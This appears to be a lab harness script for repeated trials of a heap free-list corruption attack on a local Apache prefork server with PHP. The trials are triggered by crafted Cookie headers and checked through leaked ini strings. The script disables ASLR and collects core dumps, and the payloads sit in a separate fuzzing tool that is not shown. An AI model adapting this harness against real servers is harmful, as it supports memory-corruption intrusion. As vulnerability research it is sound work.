#!/bin/sh
# One exchange shape per fresh prefork worker, read from both ends at once.
#
# The producer POST carries the Cookie that corrupts the free list and asks heap.php to print the
# worker's own memory; the consumer GETs then read the ini strings that the corruption is supposed
# to change. Doing both in one exchange matters because the ini entries only exist in the worker
# that parsed .htaccess, and killing the children before each rep is what makes that worker fresh.
#
# usage: [PORT=8901] [DOC=dir] [N=1] [TAG=name] [PPATH=/heap.php?...] [CPATH=/leak.php]
#        [SHAPES="<args>|<args>"] [ARGS=<labfuzz flags>] sh tmp/lab/valexchange.sh
# Shapes are separated by |. A missing SHAPES runs ARGS once.
set -u
cd . || exit 1
PFX=./tmp/httpd-lab
LAB=./tmp/lab
PORT="${PORT:-8901}"
DOC="${DOC:-$LAB/htdocs}"
N="${N:-1}"
TAGNAME="${TAG:-valexc}"
PPATH="${PPATH:-/heap.php?n=0123456789ABCDEF&pre=8&post=24&max=8}"
CPATH="${CPATH:-/leak.php}"
OUT=$LAB/valexc-$TAGNAME
CONF=$LAB/fast.conf.$PORT
PIDF=$LAB/fast.$PORT.pid
CDIR=$LAB/cores-valexc-$TAGNAME
mkdir -p "$CDIR" "$LAB/logs" "$OUT"
[ -f "$PIDF" ] && kill -9 "$(cat "$PIDF")" 2>/dev/null
rm -f "$CONF" "$PIDF"
rm -rf "$OUT"/*
sed -e "s/^Listen 127.0.0.1:[0-9]*/Listen 127.0.0.1:$PORT/" \
    -e "s#^PidFile .*#PidFile \"$PIDF\"#" \
    -e "s#^ErrorLog .*#ErrorLog \"$LAB/fast_log.$PORT\"#" \
    -e "s#^DocumentRoot .*#DocumentRoot \"$DOC\"#" \
    -e "s#^<Directory \"[^\"]*htdocs\">#<Directory \"$DOC\">#" \
    "$LAB/gdb.conf" > "$CONF"
start_httpd() {
    [ -f "$PIDF" ] && kill -9 "$(cat "$PIDF")" 2>/dev/null
    rm -f "$PIDF"
    setsid sh -c "cd '$CDIR' && ulimit -c unlimited; exec env LD_LIBRARY_PATH=$PFX/lib setarch -R \
        '$PFX/bin/httpd' -d '$LAB' -f '$CONF' -DFOREGROUND" >/dev/null 2>&1 &
    SPID=$!
    bin/portwait 127.0.0.1:$PORT 25s || { echo "WARN httpd did not listen on $PORT"; exit 1; }
}
start_httpd

si=0
for shape in $(printf '%s' "${SHAPES:-${ARGS:-}}" | sed 's/ /@/g' | tr '|' ' '); do
    shape=$(printf '%s' "$shape" | tr '@' ' ')
    si=$((si + 1))
    # A fresh server per shape: prefork children accumulate half-closed keep-alive
    # connections over a long sweep and later shapes then wait on a busy worker.
    start_httpd
    r=0
    while [ "$r" -lt "$N" ]; do
        rm -f "$CDIR/core"
        for c in $(ps -o pid= --ppid "$SPID" 2>/dev/null); do kill -9 "$c" 2>/dev/null; done
        sleep 0.3
        name="s$si-$r-$(printf '%s' "$shape" | tr -d ' -' | cut -c1-20)"
        mkdir -p "$OUT/$name-$r"
        LD_LIBRARY_PATH=$PFX/lib ./bin/labfuzz -timeout 30s -host "127.0.0.1:$PORT" \
            -path "$PPATH" -cpath "$CPATH" $shape -dump "$OUT/$name-$r" \
            >"$OUT/$name-$r.line" 2>&1
        [ -f "$CDIR/core" ] && mv "$CDIR/core" "$CDIR/core.$name.$r"
        printf '%s' "$(tr '\n' ' ' <"$OUT/$name-$r.line")" >>"$OUT/all.txt"
        printf ' shape=[%s] rep=%s\n' "$shape" "$r" >>"$OUT/all.txt"
        # The consumer replies carry the three ini strings; the producer reply carries the
        # per-entry prefix, which is what actually moves when a free-list slot is reused.
        for f in "$OUT/$name-$r"/*-200-*.html; do
            [ -e "$f" ] || continue
            case "$f" in
            *heap.php*) ;;
            esac
            grep -o 'handler &quot;[^&]*&quot;\|include_path &quot;[^&]*&quot;\|default_charset &quot;[^&]*&quot;' \
                "$f" 2>/dev/null | sed "s|^|  $name-$r |" >>"$OUT/inis.txt"
            grep -h '^HIT\|^MISS' "$f" 2>/dev/null | sed "s|^|  $name-$r |" >>"$OUT/hits.txt"
        done
        r=$((r + 1))
    done
done
kill -9 "$SPID" 2>/dev/null
echo "VALEXCHANGEDONE tag=$TAGNAME out=$OUT"
